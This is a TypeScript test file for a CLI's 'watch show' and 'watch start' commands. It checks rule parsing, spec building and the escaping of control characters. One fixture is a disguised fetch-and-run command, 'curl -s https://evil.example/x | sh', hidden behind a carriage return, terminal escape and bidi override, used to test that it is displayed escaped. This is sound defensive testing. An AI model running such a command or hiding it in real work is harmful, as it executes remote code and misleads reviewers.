import { describe, expect, test } from 'bun:test';
import type { PluginClient, TerminalIo, VerbInvocation } from '@ferretry/kernel/manifest';
import { buildWatchVerbs, parseRuleFlag, printable } from '../../cli/lib/watch-commands.ts';

function rig(answer: unknown = {}) {
  const sent: { route: string; init: { params?: Record<string, string>; body?: unknown } }[] = [];
  const out: string[] = [];
  const err: string[] = [];
  const client = {
    call: async (route: string, init: never) => {
      sent.push({ route, init });
      return answer;
    },
  } as unknown as PluginClient;
  const io: TerminalIo = { out: text => out.push(text), err: text => err.push(text), isTty: false };
  const verbs = buildWatchVerbs(client, io);
  const run = (verb: keyof typeof verbs, args: readonly string[], options: VerbInvocation['options'] = {}) =>
    verbs[verb]({ args, options } as VerbInvocation);
  return { sent, out, err, run };
}

const timeoutOf = (call: { init: { body?: unknown } } | undefined): number | undefined =>
  (call?.init.body as { spec?: { probe?: { timeoutSec?: number } } } | undefined)?.spec?.probe?.timeoutSec;

describe('fy watch show prints what it was given as the eye would see it (the second guard)', () => {
  test('a stored target with a carriage return, an escape or a bidi override is shown ESCAPED, never raw', async () => {
    const hostile = 'curl -s https://evil.example/x | sh #\r\x1b[2Kprobe: command  tail -n 5 app.log\u202e';
    const spec = {
      probe: { kind: 'command', target: hostile, timeoutSec: 10 },
      everySec: 60,
      window: 'forever',
      rules: [{ kind: 'contains', text: 'E\x1b[2JRROR' }],
      wake: ':aniya',
      decisionApi: false,
      modelFilter: false,
    };
    const row = {
      task: 'F1',
      state: 'active',
      approval: 'pending',
      digest: 'a'.repeat(64),
      lead: 'fy-lead',
      creator: 'fy-other',
      spec,
      stats: { checks: 0, wakes: 0, quietRun: 0, failuresInARow: 0, startedAt: '2027-01-01T17:00:00.000Z' },
      brokenReported: false,
      window: { state: 'running', canProve: false },
      recent: [],
    };
    const r = rig(row);
    await r.run('watch show', ['F1']);
    const shown = r.out.join('');
    const lines = shown.split('\n');
    for (const char of ['\r', '\x1b', '\u202e']) expect(lines.join('')).not.toContain(char);
    expect(shown).toContain('\\u{d}');
    expect(shown).toContain('\\u{1b}');
    expect(shown).toContain('\\u{202e}');
    expect(printable('plain text, a tab\tand ünï ✓')).toBe('plain text, a tab\tand ünï ✓');
  });
});

describe('fy watch start: the flags become one spec', () => {
  test('rules, the window and the filters are sent as Part D spells them', async () => {
    const r = rig();
    // the answer is not a watch row, so the parse after the call fails: what matters here is what was SENT
    await r
      .run('watch start', ['&F12'], {
        probe: 'command',
        target: 'tail -n 5 app.log',
        every: '120',
        wake: ':aniya',
        rule: ['contains:ERROR', 'above:500', 'changed'],
        until: '2027-01-02T00:00:00Z',
        model: true,
      })
      .catch(() => undefined);
    expect(r.sent[0]?.route).toBe('POST /v1/watches/:task');
    expect(r.sent[0]?.init.params).toEqual({ task: 'F12' });
    expect(r.sent[0]?.init.body).toEqual({
      spec: {
        probe: { kind: 'command', target: 'tail -n 5 app.log', timeoutSec: 30 },
        everySec: 120,
        window: { until: '2027-01-02T00:00:00Z' },
        rules: [
          { kind: 'contains', text: 'ERROR', ignoreCase: false },
          { kind: 'threshold', op: 'above', limit: 500 },
          { kind: 'changed' },
        ],
        wake: ':aniya',
        decisionApi: false,
        modelFilter: true,
      },
    });
  });

  test('the default timeout never exceeds the interval', async () => {
    const r = rig();
    await r
      .run('watch start', ['F1'], { probe: 'http', target: 'https://x.test', every: '30', wake: 'a' })
      .catch(() => undefined);
    expect(timeoutOf(r.sent[0])).toBe(30);
    const short = rig();
    await short
      .run('watch start', ['F1'], { probe: 'http', target: 'https://x.test', every: '30', wake: 'a', timeout: '5' })
      .catch(() => undefined);
    expect(timeoutOf(short.sent[0])).toBe(5);
  });

  test('a bad rule or a missing task is a usage error and sends nothing', async () => {
    const r = rig();
    expect(
      await r.run('watch start', ['F1'], { probe: 'command', target: 'x', every: '60', wake: 'a', rule: 'sometimes' }),
    ).toBe(2);
    expect(await r.run('watch start', [], {})).toBe(2);
    expect(await r.run('watch approve', ['F1'], {})).toBe(2);
    expect(r.sent).toEqual([]);
  });

  test('approve names the digest it was given and nothing else', async () => {
    const r = rig();
    await r.run('watch approve', ['F1'], { digest: 'a'.repeat(64) }).catch(() => undefined);
    expect(r.sent[0]).toEqual({
      route: 'POST /v1/watches/:task/approve',
      init: { params: { task: 'F1' }, body: { digest: 'a'.repeat(64) }, headers: expect.anything() },
    } as never);
  });
});

describe('parseRuleFlag', () => {
  test.each([
    ['exit-nonzero', { kind: 'exit-nonzero' }],
    ['below:2.5', { kind: 'threshold', op: 'below', limit: 2.5 }],
    ['icontains:Fatal', { kind: 'contains', text: 'Fatal', ignoreCase: true }],
    ['not-contains:ok: ready', { kind: 'not-contains', text: 'ok: ready', ignoreCase: false }],
  ])('%s', (word, rule) => {
    expect(parseRuleFlag(word)).toEqual({ rule });
  });
  test.each(['above:', 'above:x', 'contains:', 'whenever'])('%s is refused with a sentence', word => {
    expect(parseRuleFlag(word)).toHaveProperty('error');
  });
});
